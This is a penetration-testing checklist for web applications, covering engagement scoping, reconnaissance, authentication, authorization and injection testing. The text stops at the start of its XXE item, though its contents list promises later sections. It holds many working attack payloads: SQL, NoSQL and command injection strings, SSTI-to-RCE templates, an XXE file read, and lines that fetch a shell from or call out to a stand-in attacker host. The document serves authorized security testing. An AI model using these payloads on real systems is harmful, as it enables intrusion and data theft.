# Web Application Red Team — Master Markdown Checklist (Full)

> Complete, copy-paste-ready Markdown checklist. Every block fully expanded with procedures, payloads, tooling, evidence, reporting notes, combined impact chains, vendor deep dives, and PCAP-level smuggling examples. Save as `redteam-checklist.md`.

---

## Table of Contents

- [Block 0 — Pre-Engagement & Scoping](#block-0--pre-engagement--scoping)
- [Block 1 — Reconnaissance & OSINT](#block-1--reconnaissance--osint)
- [Block 2 — Active Recon & Mapping](#block-2--active-recon--mapping)
- [Block 3 — Authentication](#block-3--authentication)
- [Block 4 — Authorization](#block-4--authorization)
- [Block 5 — Injection](#block-5--injection)
- [Block 6 — Client-Side](#block-6--client-side)
- [Block 7 — Server-Side & Business Logic](#block-7--server-side--business-logic)
- [Block 8 — API](#block-8--api)
- [Block 9 — Cloud & Infrastructure](#block-9--cloud--infrastructure)
- [Block 10 — Cryptography & Data Protection](#block-10--cryptography--data-protection)
- [Block 11 — Detection & Response (Purple Team)](#block-11--detection--response-purple-team)
- [Block 12 — Reporting & Post-Engagement](#block-12--reporting--post-engagement)
- [Part 3 — Combined Impact Chains](#part-3--combined-impact-chains)
- [Part 4 — Vendor Deep Dives](#part-4--vendor-deep-dives)
- [Part 5 — PCAP-Level Smuggling Examples](#part-5--pcap-level-smuggling-examples)
- [Appendix A — Tool Map](#appendix-a--tool-map)
- [Appendix B — Critical Notes](#appendix-b--critical-notes)
- [Appendix C — Executive One-Pager](#appendix-c--executive-one-pager)

---

## Block 0 — Pre-Engagement & Scoping

### 0.1 Objective
Establish legal, operational, and technical boundaries so testing is authorized, safe, defensible, and reproducible. Poor scoping is the #1 cause of engagement failure, legal exposure, and missed findings.

### 0.2 Legal & Authorization
- [ ] Signed Statement of Work (SoW) with explicit authorization
- [ ] Master Services Agreement (MSA) in place
- [ ] Non-Disclosure Agreement (NDA) signed by all testers
- [ ] Written Letter of Authorization (LOA) listing targets
- [ ] Insurance confirmed (Professional Indemnity, Cyber, E&O)
- [ ] Data Processing Agreement (GDPR Art. 28) if PII accessible
- [ ] Breach notification obligations documented
- [ ] Compliance scope confirmed (PCI-DSS, HIPAA, SOC2, ISO 27001, NIS2, DORA)
- [ ] Signatory authority verified (CISO/CTO/Legal)

**Evidence:** Signed SoW, NDA, LOA, insurance cert, DPA.

**Red flags:** Verbal-only authorization; non-decision-maker signatory; no kill-switch contact.

### 0.3 Scope Definition
- [ ] In-scope domains (exact FQDNs, wildcards)
- [ ] In-scope IP ranges / CIDR blocks
- [ ] In-scope APIs (REST, GraphQL, gRPC, WebSocket)
- [ ] In-scope mobile backends
- [ ] In-scope cloud accounts (AWS/GCP/Azure)
- [ ] Out-of-scope: third-party SaaS, payment processors, production DB
- [ ] Out-of-scope: DoS/DDoS, physical, social engineering
- [ ] Explicit exclusions documented (endpoints, rate limits)
- [ ] Asset inventory built (URL/IP, owner, env, auth, data class)
- [ ] Wildcard scope clarified (subsidiaries, shared infra)
- [ ] Staging↔production parity confirmed

**Evidence:** Asset inventory spreadsheet; signed scope confirmation.

**Red flags:** "Test everything" without asset list; wildcards covering shared infra; production DB in scope without read-only guarantee.

### 0.4 Rules of Engagement (ROE)
- [ ] Permitted techniques (passive, active, exploitation, post-exploitation)
- [ ] Prohibited techniques (destructive, data modification, DoS)
- [ ] Testing window (business hours vs off-hours; blackout dates)
- [ ] Rate limits / throttling requirements
- [ ] Emergency contact (primary + secondary, 24/7 phone)
- [ ] Kill-switch procedure (phone, Slack, PGP email; authority)
- [ ] Encrypted communication channel (Signal/Threema/PGP)
- [ ] Critical finding escalation path (≤1h notification)
- [ ] Incident handling if production outage occurs

**Evidence:** ROE signed by both parties; contact list; kill-switch procedure.

**Red flags:** No kill-switch; testing window overlaps critical business events; no encrypted channel.

### 0.5 Test Environment & Accounts
- [ ] Test accounts: min 2 roles (user + admin)
- [ ] Multi-tenant accounts (tenant A + B)
- [ ] API keys / tokens per role
- [ ] Staging vs production decision documented
- [ ] Baseline security posture reviewed (previous reports, known issues)
- [ ] Test data seeded (orders, messages, files, payments)
- [ ] Account cleanup procedure post-engagement

**Evidence:** Encrypted credential vault; parity confirmation; seed data list.

**Red flags:** Only one account; staging diverges from production; no admin account.

### 0.6 Logistics
- [ ] Tester IP allowlisting (if required — note threat model change)
- [ ] VPN / jump host access (if required)
- [ ] Tooling prepared (Burp Pro, OAST, VPS, cracking rig)
- [ ] Encrypted evidence storage (retention policy)
- [ ] Reporting template agreed
- [ ] Debrief meeting scheduled (≤5 business days post-report)

---

## Block 1 — Reconnaissance & OSINT

### 1.1 Objective
Map external attack surface without touching target infrastructure; harvest credentials, secrets, internal URLs. Passive recon is undetectable and provides foundation for all active testing.

### 1.2 Subdomain & DNS
- [ ] Passive enumeration (`amass enum -passive -d target.com`, `subfinder -d target.com -all -recursive`, `assetfinder --subs-only`)
- [ ] Certificate Transparency (`curl -s "https://crt.sh/?q=%25.target.com&output=json" | jq -r '.[].name_value' | sort -u`)
- [ ] Censys certificate search
- [ ] DNS brute-force (`dnsx -d target.com -w wordlist.txt -a -resp`)
- [ ] Permutation scanning (`alterx -l subs.txt | dnsx -a -resp`; patterns: `{dev,staging,test,uat,qa,prod}-{api,admin,app,portal}`, `{api,app,admin}{1,2,3}`)
- [ ] Subdomain takeover (`subjack -w subs.txt -t 100 -ssl`; nuclei takeover templates)
- [ ] Wildcard DNS detection (`dig random.target.com`)
- [ ] Zone transfer attempt (`dig AXFR target.com @ns1.target.com`)
- [ ] DNS records dump (A/AAAA/CNAME/MX/TXT/SPF/DMARC/DKIM/CAA/NS)
- [ ] SPF/DMARC misconfiguration (`v=spf1 +all`, missing DMARC)
- [ ] DNSSEC validation status

**Tooling:** amass, subfinder, assetfinder, dnsx, massdns, alterx, subjack, nuclei.

**Evidence:** Subdomain list + IPs; takeover candidates; DNS dump; screenshots.

**Reporting:** Takeover → High/Critical; SPF/DMARC misconfig → Low/Medium; forgotten staging → Medium.

### 1.3 Infrastructure Mapping
- [ ] ASN mapping (`asnmap -d target.com`; `whois -h whois.radb.net -- '-i origin AS12345'`)
- [ ] IP range enumeration from ASN
- [ ] Reverse DNS (`dig -x 1.2.3.4`; `dnsx -ptr -l ips.txt`)
- [ ] Shodan / Censys / FOFA (`shodan search "hostname:target.com"`)
- [ ] Favicon hash matching (`favfreak.py -u https://target.com` → Shodan `http.favicon.hash:<hash>`)
- [ ] TLS certificate analysis (`testssl.sh target.com`; extract SANs)
- [ ] CDN detection & origin IP discovery (SecurityTrails, ViewDNS, SPF, MX, direct IP + Host header)
- [ ] Historical IP resolution

**Tooling:** asnmap, whois, dnsx, Shodan, Censys, FOFA, favfreak, testssl.sh, SecurityTrails.

**Reporting:** Origin IP exposure → Medium; non-standard exposed services → Medium/High.

### 1.4 Technology Fingerprinting
- [ ] Web framework (`Wappalyzer`, `whatweb -a 3`, BuiltWith)
- [ ] Server software/version (headers `Server`, `X-Powered-By`, `X-AspNet-Version`)
- [ ] Language/runtime (cookie names: `PHPSESSID`, `JSESSIONID`, `ASP.NET_SessionId`)
- [ ] CMS detection + version (`wpscan --url`, `droopescan`)
- [ ] JS libraries + versions (`retire.js`; `nuclei -t technologies/`)
- [ ] API gateway (`X-Amzn-RequestId`, `X-Kong-*`, `X-Envoy-*`)
- [ ] Load balancer
- [ ] WAF detection (`wafw00f https://target.com`)
- [ ] Auth provider (redirects to `*.auth0.com`, `*.okta.com`, `login.microsoftonline.com`)
- [ ] Database hints (error messages, ORM behavior)

**Tooling:** Wappalyzer, whatweb, BuiltWith, wpscan, droopescan, retire.js, wafw00f, nuclei.

**Reporting:** Outdated CVE → High/Critical; version disclosure → Low; WAF absent → Info.

### 1.5 Data Leakage & OSINT
- [ ] Google/Bing dorks (`site:`, `inurl:`, `filetype:`, `intitle:`, `intext:`)
- [ ] GitHub/GitLab/Bitbucket org search (`org:target`)
- [ ] Secret scanning (`trufflehog github --org=target`; `gitleaks detect`)
- [ ] Pastebin/Ghostbin/Rentry (`site:pastebin.com "target.com"`)
- [ ] Breach data (HIBP domain search, DeHashed, LeakCheck)
- [ ] Wayback (`waybackurls target.com | tee urls.txt`)
- [ ] GAU (`gau target.com`)
- [ ] Katana JS crawl (`katana -u https://target.com -js-crawl -d 3 | tee js.txt`)
- [ ] LinkFinder/xnLinkFinder/JSleak (`LinkFinder -i js.txt -o cli`)
- [ ] Source maps (`//# sourceMappingURL=` → `sourcemapper`)
- [ ] Cloud storage (S3 naming `target-assets`, `target-backup`, `target-dev`; GrayhatWarfare; `s3scanner`)
- [ ] Email/employee enum (Hunter.io, LinkedIn, RocketReach)
- [ ] Job postings analysis
- [ ] Mobile app decompile (`apktool d app.apk`; `strings app.apk | grep -i "api\|key\|secret"`; MobSF)
- [ ] Documentation leakage (Confluence, Notion, wikis)

**Tooling:** Google/Bing, GitHub search, trufflehog, gitleaks, waybackurls, gau, katana, LinkFinder, JSleak, s3scanner, GrayhatWarfare, apktool, MobSF.

**Reporting:** Leaked prod creds → Critical; S3 with PII → Critical; internal URL → Low/Medium; JS API key → High.

### 1.6 Credential Intelligence
- [ ] Vendor default credentials research (`admin:admin`, `admin:password`, `root:root`)
- [ ] Leaked credentials in breach data
- [ ] Username convention analysis (`first.last`, `f.last`, `firstl`)
- [ ] API key leakage in public repos/JS

**Reporting:** Default creds working → Critical; credential stuffing success → Critical.

---

## Block 2 — Active Recon & Mapping

### 2.1 Objective
Actively discover live hosts, services, content, parameters, JS endpoints, and defenses. Active recon is detectable — coordinate with client if stealth required.

### 2.2 Host & Service Discovery
- [ ] Port scanning (`naabu -host target.com -top-ports 1000`; `nmap -sV -sC -p- --min-rate 1000`)
- [ ] Service/version detection (`nmap -sV --version-intensity 9`)
- [ ] UDP scanning (`nmap -sU --top-ports 50`, if in scope)
- [ ] Virtual host enumeration (`ffuf -u https://target.com -H "Host: FUZZ.target.com" -w vhosts.txt -fs 0`)
- [ ] HTTP probing (`httpx -l subs.txt -status-code -title -tech-detect -web-server`)
- [ ] Screenshots (`gowitness file -f httpx.txt`; `aquatone`)
- [ ] TLS config (`testssl.sh --full`; `sslyze --regular`)

**Tooling:** naabu, nmap, ffuf, httpx, gowitness, aquatone, testssl.sh, sslyze.

**Reporting:** Exposed SSH/RDP/DB → Medium/High; weak TLS → Medium; default pages → Low.

### 2.3 Content Discovery
- [ ] Directory brute-force (`ffuf -u https://target.com/FUZZ -w raft-medium-directories.txt -mc 200,301,302,403`)
- [ ] Extension fuzzing (`-e .php,.bak,.old,.zip,.tar.gz,.sql`)
- [ ] Recursive (`feroxbuster -u https://target.com -w wordlist.txt -x php,html,js -r`)
- [ ] Hidden files (`.git/HEAD`, `.git/config`, `.env`, `.svn/entries`, `.DS_Store`, `WEB-INF/web.xml`, `META-INF/`)
- [ ] Backup files (`backup.zip`, `db.sql`, `config.php.bak`, `www.zip`, `site.tar.gz`)
- [ ] Well-known (`/robots.txt`, `/sitemap.xml`, `/.well-known/security.txt`, `/crossdomain.xml`, `/clientaccesspolicy.xml`)
- [ ] API docs (`/swagger.json`, `/openapi.json`, `/api-docs`, `/v2/api-docs`, `/graphql`, `/graphiql`, `/altair`)
- [ ] Admin panels (`/admin`, `/administrator`, `/wp-admin`, `/phpmyadmin`, `/manager/html`, `/console`)
- [ ] Spring actuator (`/actuator`, `/actuator/env`, `/actuator/heapdump`, `/actuator/threaddump`, `/actuator/mappings`)
- [ ] Metrics/debug (`/metrics`, `/health`, `/debug/pprof`, `/debug/vars`, `/trace`)

**Tooling:** ffuf, feroxbuster, gobuster, dirsearch, SecLists, nuclei.

**Reporting:** `.git/` → High; actuator heapdump/env → High/Critical; swagger prod → Low/Medium; backup → High.

### 2.4 Parameter & Input Discovery
- [ ] Parameter discovery (`arjun -u https://target.com/api/endpoint -m GET,POST`; `x8 -u ...`; `ParamSpider -d target.com`)
- [ ] Hidden parameter brute-force (`ffuf -u "https://target.com/api?FUZZ=test" -w params.txt -fs 0`)
- [ ] HTTP method enumeration (`curl -X OPTIONS -i`; test PUT/DELETE/PATCH/TRACE)
- [ ] Content-Type confusion matrix (JSON→form, form→JSON, XML→JSON)
- [ ] Header injection points (`X-Forwarded-For`, `X-Real-IP`, `X-Originating-IP`, `User-Agent`, `Referer`, `X-Original-URL`, `X-Rewrite-URL`)
- [ ] Cookie parameter analysis (injection, tampering, predictability)
- [ ] Path parameter analysis (`/user/123` — IDOR, traversal)

**Tooling:** Arjun, x8, ParamSpider, ffuf, Burp Intruder.

**Reporting:** Hidden admin param → Medium/High; method override → Medium.

### 2.5 JavaScript & Client-Side Analysis
- [ ] JS enumeration (`katana -u https://target.com -js-crawl -d 3`; `gau target.com | grep "\.js"`)
- [ ] Endpoint extraction (`LinkFinder -i js.txt -o cli`; `xnLinkFinder`; `JSleak -f js.txt`)
- [ ] Secret extraction (`trufflehog filesystem --directory=js/`; regex `api_key|secret|token|password|aws_|AIza`)
- [ ] Source maps (`//# sourceMappingURL=` → fetch `.map` → `sourcemapper`)
- [ ] DOM sinks/sources (manual + DOM Invader; `innerHTML`, `eval`, `document.write`, `location.hash`, `postMessage`)
- [ ] SPA routing (client-side routes `/app/*`; test auth on each)
- [ ] postMessage handlers (`addEventListener('message'`)
- [ ] WebSocket endpoints (`new WebSocket(`)
- [ ] Third-party script inventory + SRI

**Tooling:** katana, gau, waybackurls, LinkFinder, xnLinkFinder, JSleak, trufflehog, sourcemapper, DOM Invader.

**Reporting:** Hardcoded API key → High/Critical; source map → Low/Medium; DOM XSS sink → Medium/High.

### 2.6 WAF & Defenses
- [ ] WAF fingerprint (`wafw00f https://target.com`; manual `' OR 1=1--`)
- [ ] Bypass techniques (encoding, double URL, Unicode, HTML entities, case, comment `/*!50000SELECT*/`, chunked, HTTP/2, param pollution)
- [ ] Rate-limit mapping (429/403 thresholds; per-IP/user/endpoint)
- [ ] IP block threshold (careful — may lock tester out)
- [ ] CDN origin bypass (direct IP + Host header)
- [ ] Security header inventory (CSP, HSTS, X-Frame-Options, X-Content-Type-Options, Referrer-Policy, Permissions-Policy)

**Tooling:** wafw00f, Burp, curl.

**Reporting:** WAF bypass → context; missing headers → Low; weak CSP → Medium (if XSS).

---

## Block 3 — Authentication

### 3.1 Objective
Break, bypass, or weaken authentication. Authentication is the front door — flaws here are often Critical.

### 3.2 Login Mechanisms
- [ ] Default credentials (`admin/admin`, `admin/password`, `admin/admin123`, `root/root`, `test/test`, vendor defaults)
- [ ] Username/email enumeration (response message, status code, length, timing)
- [ ] Brute-force protection (100 fails → lockout/CAPTCHA/rate limit)
- [ ] Bypass: IP rotation (`X-Forwarded-For`), case variation (`Admin` vs `admin`), whitespace, Unicode normalization
- [ ] Credential stuffing resistance
- [ ] Password policy (length, complexity, breached password check: `123456`, `password`, `qwerty`)
- [ ] Account lockout (threshold 5? 10?; duration 5 min? permanent?; bypass)
- [ ] Verbose error messages (stack traces, DB info, internal paths)
- [ ] SQLi in login (`' OR 1=1--`, `admin'--`, `' OR '1'='1`)
- [ ] NoSQLi (`{"username":{"$ne":null},"password":{"$ne":null}}`, `username[$ne]=admin`)
- [ ] Array injection (`username[]=admin&password[]=anything`)
- [ ] Response manipulation (`{"success":false}`→`true`, 401→200)

**Payloads:**
```
' OR 1=1--
' OR '1'='1
admin'--
{"username":{"$ne":null},"password":{"$ne":null}}
username[$ne]=admin&password[$ne]=admin
```

**Tooling:** Burp Intruder, ffuf, hydra, sqlmap.

**Reporting:** Auth bypass → Critical; username enumeration → Low/Medium; no brute protection → Medium; verbose errors → Low.

### 3.3 Registration
- [ ] Mass account creation (100 registrations; rate limit/CAPTCHA)
- [ ] Email verification bypass (`test@x.com` vs `test+1@x.com` vs trailing dot `test@x.com.`; access app without verifying)
- [ ] Disposable email acceptance (`mailinator.com`, `temp-mail.org`)
- [ ] Username enumeration (register existing)
- [ ] Privilege assignment (intercept: `role=admin`, `isAdmin=true`, `verified=true`)
- [ ] Invitation code bypass (empty/null/predictable/reuse)
- [ ] Workflow bypass (skip verification; call post-registration endpoint directly)

**Reporting:** Mass creation → Medium; verification bypass → Medium/High; privilege assignment → Critical.

### 3.4 Multi-Factor Authentication (MFA/2FA)
- [ ] OTP brute-force (1000 attempts; 6-digit = 1M combos, ~16h at 10 req/s)
- [ ] OTP reuse (same OTP twice)
- [ ] OTP leakage (response body, headers, logs)
- [ ] Response manipulation (failed → `{"success":true}`)
- [ ] Backup code weakness (predictable, reusable, no expiry)
- [ ] MFA disable without re-auth (direct API)
- [ ] MFA bypass via API (access `/dashboard` directly without completing MFA)
- [ ] Push notification fatigue (50 pushes; account lockout)
- [ ] TOTP secret leakage (QR code response, API response)
- [ ] TOTP window manipulation (-1, +1, +2 windows)
- [ ] Remember-device token (predictable, long-lived, invalidated on password change?)
- [ ] MFA downgrade (remove `mfa_token`; `mfa_required=false`)

**Tooling:** Burp, `oathtool` for TOTP.

**Reporting:** MFA bypass → Critical; OTP brute-force → High; OTP reuse → Medium; disable w/o re-auth → High.

### 3.5 Password Reset
- [ ] Token entropy (collect 10; length, charset, randomness)
- [ ] Token reuse (same token twice)
- [ ] Token expiry (1h, 24h)
- [ ] Host header injection (`Host: attacker.com`; reset link uses attacker host?)
- [ ] User enumeration (valid vs invalid email)
- [ ] Referer leakage (token leaks to third-party resources)
- [ ] Email scanner prefetch (token invalidated on prefetch?)
- [ ] Token in URL (logs, browser history)
- [ ] Reset without token (`POST /reset` with `email=victim@x.com`, no token)
- [ ] IDOR reset (change `user_id`)
- [ ] Security question weakness (guessable, brute-force)

**Reporting:** Predictable token → Critical; host header injection → High; enumeration → Low/Medium; reset w/o token → Critical.

### 3.6 Session Management
- [ ] Session fixation (`sessionid=attacker_controlled`; login; ID changes?)
- [ ] Token entropy (collect 10; analyze)
- [ ] Idle timeout (30 min, 1h); absolute timeout (8h, 24h)
- [ ] Logout server-side invalidation (back button; replay old cookie)
- [ ] Concurrent sessions (2 devices; both active? one invalidates other?)
- [ ] Token in URL (`?sessionid=`)
- [ ] Session hijack via XSS (`document.cookie` — HttpOnly?)
- [ ] Cookie flags (Secure, HttpOnly, SameSite=Lax/Strict/None, `__Host-`, Domain, Path)
- [ ] Remember-me token (predictable? server-side invalidation on logout? on password change?)
- [ ] Session invalidation on password change / role change

**Tooling:** Burp, browser dev tools.

**Reporting:** Fixation → High; no logout invalidation → Medium; missing HttpOnly → Medium (chain w/ XSS → High); no timeout → Low/Medium.

### 3.7 OAuth 2.0 / OIDC
- [ ] redirect_uri validation:
  - `redirect_uri=https://attacker.com`
  - `redirect_uri=https://target.com.attacker.com`
  - `redirect_uri=https://target.com/../attacker`
  - `redirect_uri=https://target.com/callback/../../attacker`
  - `redirect_uri=https://target.com@attacker.com`
  - `redirect_uri=https://target.com%2F@attacker.com`
  - `redirect_uri=https://target.com/callback?next=https://attacker.com`
  - `redirect_uri=http://localhost:8080/callback`
  - `redirect_uri=http://127.0.0.1/callback`
- [ ] state parameter (remove; reuse; empty; CSRF protection)
- [ ] PKCE (public clients: `code_challenge` required? try without; `plain` vs `S256`)
- [ ] Token leakage (Referer, fragment, history, logs)
- [ ] Authorization code reuse (use twice; second invalidates tokens?)
- [ ] Scope escalation (`scope=admin`)
- [ ] Implicit flow (`response_type=token` allowed? token in fragment)
- [ ] Client secret leakage (JS, mobile)
- [ ] Token exchange (`grant_type` manipulation)
- [ ] ID token validation (`iss`, `aud`, `exp`, `nonce`, signature)
- [ ] Email mismatch ATO (register `victim@x.com` via OAuth provider that doesn't verify)
- [ ] Pre-ATO (register victim email with password; victim logs in via OAuth; accounts merge?)

**Payloads:**
```
redirect_uri=https://attacker.com
redirect_uri=https://target.com.attacker.com
redirect_uri=https://target.com@attacker.com
redirect_uri=https://target.com%2f@attacker.com
redirect_uri=https://target.com/callback?next=https://attacker.com
```

**Tooling:** Burp, OAuth playground.

**Reporting:** redirect_uri bypass → Critical; missing state → Medium; token leakage → High; pre-ATO → Critical.

### 3.8 SAML
- [ ] XSW (XML Signature Wrapping — SAML Raider)
- [ ] Signature validation bypass (remove; `SignatureMethod: none`; self-signed)
- [ ] Comment injection (`admin@target.com<!-- -->.attacker.com`)
- [ ] XXE in SAML (`<!DOCTYPE` + external entity)
- [ ] Replay (`AssertionID` tracked?)
- [ ] Audience restriction bypass (`Audience` change)
- [ ] Recipient validation bypass (`Recipient` change)
- [ ] Signature stripping (remove `<Signature>`)

**Tooling:** SAML Raider (Burp).

**Reporting:** XSW → Critical; signature bypass → Critical; replay → High.

### 3.9 JWT
- [ ] `alg:none` (`{"alg":"none"}`; remove signature)
- [ ] Algorithm confusion (`RS256`→`HS256`; sign with public key as HMAC secret)
- [ ] Weak HMAC secret (`hashcat -m 16500 jwt.txt wordlist.txt`; `jwt_tool`)
- [ ] `kid` injection (`../../../../etc/passwd`; `' UNION SELECT 'secret'--`; `|id`)
- [ ] `jku`/`x5u` injection (attacker-controlled JWKS)
- [ ] `exp`/`nbf`/`iat` validation (remove `exp`; past `exp`; future `nbf`)
- [ ] Claim tampering (`role:user`→`admin`; `user_id`; `tenant_id`)
- [ ] JWK injection (embed `jwk` in header)
- [ ] JWT in URL/logs
- [ ] Refresh token rotation (use twice; old invalidated?)
- [ ] Token revocation (logout; still valid?)

**Payloads:**
```
{"alg":"none","typ":"JWT"}
{"alg":"HS256","typ":"JWT"} (signed with public key)
{"kid":"../../../../dev/null","alg":"HS256"}
{"jku":"https://attacker.com/jwks.json"}
```

**Tooling:** jwt_tool, hashcat, Burp JWT Editor.

**Reporting:** `alg:none` → Critical; weak secret → Critical; claim tampering → Critical; no expiry → Medium.

### 3.10 API Authentication
- [ ] API key in URL (logs, Referer, history)
- [ ] API key in client-side code (JS, mobile)
- [ ] API key scope (read-only key doing writes)
- [ ] Basic auth over HTTP (cleartext)
- [ ] Bearer token leakage (Referer, logs, URL)
- [ ] Token expiry (expires? refresh flow?)
- [ ] HMAC signature replay (timestamp validation)
- [ ] mTLS bypass (client cert required? try without)

**Reporting:** Key in URL → Medium; scope bypass → High; Basic over HTTP → High; no expiry → Medium.

---

## Block 4 — Authorization

### 4.1 Objective
Verify users only access authorized resources/functions. Authorization flaws are the most common Critical findings (OWASP API #1 BOLA, #5 BFLA).

### 4.2 Object-Level (IDOR / BOLA)
- [ ] Sequential ID enumeration (`GET /api/user/1`, `/api/user/2`)
- [ ] UUID v1 (time-based, predictable) vs v4 (random)
- [ ] IDOR in GET/PUT/DELETE/PATCH
- [ ] IDOR in file downloads (`/download?file_id=123` → `124`)
- [ ] IDOR in profile updates (`PUT /api/user/123` with `{"email":"attacker@x.com"}`)
- [ ] IDOR in password change (`POST /api/user/123/password`)
- [ ] IDOR in invoice/receipt (`GET /invoice/123` → `124`)
- [ ] IDOR in messaging (`GET /api/messages?conversation_id=123`)
- [ ] Parameter pollution (`?id=1&id=2`; `?id=1,2`; `?id[]=1&id[]=2`)
- [ ] JSON body manipulation (`{"id":123}`→`{"id":124}`; `{"user_id":123}`→`{"user_id":124}`)
- [ ] Nested object IDOR (`{"order":{"id":123,"user_id":456}}` → change `user_id`)

**Tooling:** Burp Autorize, Repeater, ffuf.

**Reporting:** PII IDOR → High/Critical; financial IDOR → Critical; admin function IDOR → Critical.

### 4.3 Function-Level (BFLA)
- [ ] Admin endpoints as regular user (`GET /api/admin/users`)
- [ ] Hidden API routes (`/api/internal/*`, `/api/v1/admin/*`)
- [ ] HTTP method bypass (`GET /api/admin/users` → `POST`, `PUT`, `DELETE`)
- [ ] Path bypass (`/admin` → `/admin/`, `/Admin`, `/ADMIN`, `/admin%2f`, `//admin`, `/./admin`, `/admin/.`, `/admin..;/`)
- [ ] Header bypass (`X-Original-URL: /admin`, `X-Rewrite-URL: /admin`, `X-Forwarded-For: 127.0.0.1`, `X-Forwarded-Host: localhost`)
- [ ] Case sensitivity (`/ADMIN`, `/Admin`, `/aDmIn`)
- [ ] Trailing slash/dot (`/admin/`, `/admin/.`, `/admin..;/`)
- [ ] URL encoding (`/%61dmin`, `/%2e/admin`)
- [ ] Unicode normalization (`/ａｄｍｉｎ`)

**Payloads:**
```
GET /api/admin/users (as user)
GET /admin/ (trailing slash)
GET /Admin (case)
GET /admin%2f (encoding)
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Forwarded-For: 127.0.0.1
```

**Reporting:** BFLA → Critical; path/header bypass → High/Critical.

### 4.4 Privilege Escalation
- [ ] Vertical escalation (user→admin; admin endpoints, UI routes, API)
- [ ] Horizontal escalation (userA→userB; IDOR covered)
- [ ] Role/permission matrix (guest/user/moderator/admin × CRUD × resource)
- [ ] Multi-tenant isolation (tenant A→B; `tenant_id` in body/JWT/cookie)
- [ ] Mass assignment (`{"role":"admin","isAdmin":true,"balance":999999,"verified":true}`)
- [ ] GraphQL field-level auth (`user(id:123){email, ssn, role}` as regular user)
- [ ] API versioning bypass (`/v1/users` secure vs `/v2/users` less secure)
- [ ] Client-side auth only (disable JS; access admin routes; modify local state)
- [ ] WebSocket channel auth (subscribe to `user:123` as user 456)

**Reporting:** Vertical → Critical; horizontal → Critical; tenant leak → Critical; mass assignment → Critical.

### 4.5 Context-Based
- [ ] Workflow state bypass (skip approval; call final endpoint directly)
- [ ] Time-based access (before/after window; server time via headers)
- [ ] Geo-restriction bypass (`X-Forwarded-For: 1.2.3.4` allowed country)
- [ ] IP restriction bypass (`X-Forwarded-For`, `X-Real-IP`, `X-Originating-IP`)
- [ ] Feature flag tampering (`{"feature_premium":true}`; localStorage)
- [ ] Subscription tier bypass (free user accessing premium; `tier` param)

**Reporting:** Workflow bypass → High; geo bypass → Medium; flag tampering → Medium/High.

---

## Block 5 — Injection

### 5.1 Objective
Inject malicious input interpreted as code/commands. Injection remains OWASP #3 (2021) and is often Critical.

### 5.2 SQL Injection
- [ ] Error-based (`'`, `"`, `\`, `')`, `'))`)
- [ ] Boolean blind (`' AND 1=1--` vs `' AND 1=2--`)
- [ ] Time blind (`' AND SLEEP(5)--` MySQL; `'; WAITFOR DELAY '0:0:5'--` MSSQL; `' AND pg_sleep(5)--` PostgreSQL)
- [ ] UNION-based (`' UNION SELECT 1,2,3--`; increment columns)
- [ ] Out-of-band (`LOAD_FILE('\\\\attacker.com\\a')` MySQL; `xp_dirtree '\\attacker.com\a'` MSSQL; interactsh)
- [ ] Second-order (inject in profile; trigger in admin report)
- [ ] ORM injection (HQL `' OR 1=1--`; JPQL)
- [ ] Header injection (`User-Agent: ' OR 1=1--`; `Referer`; `X-Forwarded-For`)
- [ ] Cookie injection (`session=' OR 1=1--`)
- [ ] JSON/XML body (`{"username":"admin'--"}`)
- [ ] WAF bypass (`/*!50000SELECT*/`, `%27`, `%2527`, `UNION%0aSELECT`, case variation)
- [ ] Stacked queries (`'; DROP TABLE users--` — careful)
- [ ] File read/write (`LOAD_FILE('/etc/passwd')`; `INTO OUTFILE '/var/www/shell.php'`)

**Payloads:**
```
' OR 1=1--
' AND SLEEP(5)--
' UNION SELECT 1,2,3--
' AND LOAD_FILE('/etc/passwd')--
' ; WAITFOR DELAY '0:0:5'--
```

**Tooling:** sqlmap, Burp.

**Reporting:** SQLi → Critical; blind → High; second-order → High.

### 5.3 NoSQL Injection
- [ ] MongoDB operators (`$ne`, `$gt`, `$where`, `$regex`)
- [ ] Auth bypass (`{"username":{"$ne":null},"password":{"$ne":null}}`)
- [ ] Array injection (`username[$ne]=admin`)
- [ ] JavaScript in `$where` (`{"$where":"sleep(5000)"}`)
- [ ] Regex (`{"username":{"$regex":"^admin"}}`)
- [ ] CouchDB/Cassandra

**Payloads:**
```
{"username":{"$ne":null},"password":{"$ne":null}}
username[$ne]=admin&password[$ne]=admin
{"username":{"$regex":"^admin"}}
{"$where":"sleep(5000)"}
```

**Tooling:** Burp, NoSQLMap.

**Reporting:** Auth bypass → Critical; injection → High.

### 5.4 Command Injection
- [ ] OS command (`; id`, `| id`, `&& id`, `|| id`, `$(id)`, `` `id` ``)
- [ ] Blind (`; sleep 5`; `| ping -c 5 attacker.com`; OAST)
- [ ] Argument injection (`curl --output /var/www/shell.php http://attacker.com/shell.php`; `tar --checkpoint=1 --checkpoint-action=exec=sh shell.sh`)
- [ ] Filter bypass (`c\at /etc/passwd`, `c'a't`, `${IFS}`, `$@`, `%0a`)
- [ ] Filename injection (`file; id.pdf`; `file$(id).pdf`)
- [ ] Header injection (`User-Agent: ; id`)

**Payloads:**
```
; id
| id
&& id
$(id)
`id`
; sleep 5
c\at /etc/passwd
${IFS}id
```

**Tooling:** commix, Burp.

**Reporting:** → Critical (RCE).

### 5.5 Template Injection (SSTI)
- [ ] Detection (`{{7*7}}`→`49` Jinja2/Twig; `${7*7}` Freemarker/Velocity; `<%= 7*7 %>` ERB; `#{7*7}` Ruby)
- [ ] Jinja2 (`{{config}}`, `{{''.__class__.__mro__[1].__subclasses__()}}`, `{{cycler.__init__.__globals__.os.popen('id').read()}}`)
- [ ] Twig (`{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`)
- [ ] Freemarker (`<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`)
- [ ] Velocity (`#set($x='')#set($rt=$x.class.forName('java.lang.Runtime').getRuntime())$rt.exec('id')`)
- [ ] ERB (`<%= system('id') %>`)
- [ ] Handlebars/EJS
- [ ] Polyglot
- [ ] Sandbox escape (`SandboxedEnvironment` bypass)
- [ ] SSTI→RCE (read files, execute commands)

**Payloads:**
```
{{7*7}}
{{config}}
{{''.__class__.__mro__[1].__subclasses__()}}
{{cycler.__init__.__globals__.os.popen('id').read()}}
<%= system('id') %>
```

**Tooling:** tplmap, Burp.

**Reporting:** SSTI → Critical (RCE); no RCE → High.

### 5.6 XML External Entity (XXE)
- [ ] In-band file read (`<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`)
